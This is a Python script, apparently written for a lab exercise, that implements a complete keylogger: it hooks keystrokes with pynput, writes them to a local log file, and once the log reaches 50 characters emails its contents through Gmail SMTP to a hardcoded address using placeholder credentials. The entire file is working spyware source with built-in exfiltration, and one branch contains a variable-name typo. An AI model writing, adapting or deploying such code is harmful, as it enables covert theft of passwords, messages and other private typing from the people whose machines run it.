import smtplib
from pynput import keyboard as kb
from email.message import EmailMessage

ignr = {
	kb.Key.alt,
	kb.Key.alt_r,
	kb.Key.alt_gr,
	kb.Key.ctrl,
	kb.Key.ctrl_r,
	kb.Key.shift,
	kb.Key.shift_r,
	kb.Key.cmd,
	kb.Key.cmd_r,
}

arq_log = "arq_log.txt"

limit_car = 50

SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
EMAIL_SRC = "email.exeplo@email.com"
EMAIL_DST = "email.exemplo@email.com"
PASS_EMAIL ="abcd efgh ijkl mnop"

def envio_email(cont):
    msg = EmailMessage()
    msg["Subject"] = "Dados capturados no laboratorio"
    msg["From"] = EMAIL_SRC
    msg["To"] = EMAIL_DST
    msg.set_content(cont)

    with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=15) as conec:
        conec.ehlo()
        conec.starttls()
        conec.ehlo()
        conec.login(EMAIL_SRC, PASS_EMAIL)
        conec.send_message(msg)

def press(tec):
	with open(arq_log, "a", encoding="utf-8") as arq:
		try:
			if tec.char is not None:
				arq.write(tec.char)
			elif tec not in ignr:
				arq.write(f"[{tect}] ")
		except AttributeError:
			if tec == kb.Key.space:
				arq.write(" ")
			elif tec == kb.Key.backspace:
				arq.write("[<]")
			elif tec == kb.Key.enter:
				arq.write("\n")
			elif tec == kb.Key.tab:
				arq.write("\t")
			elif tec == kb.Key.esc:
				arq.write("[ESC]")
			elif tec in ignr:
				pass
			else:
				arq.write(f"[{tec}] ")
	with open(arq_log, "r", encoding="utf-8") as arq:
		text = arq.read()
	if len(text)>=limit_car:
		try:
			 envio_email(text)
		except Exception as erro:
			print (f"erro ao enviar: {erro}")
		else:
			with open(arq_log, "w", encoding="utf-8") as arq:
				arq.write("")


with kb.Listener(on_press=press) as lt:
	lt.join()
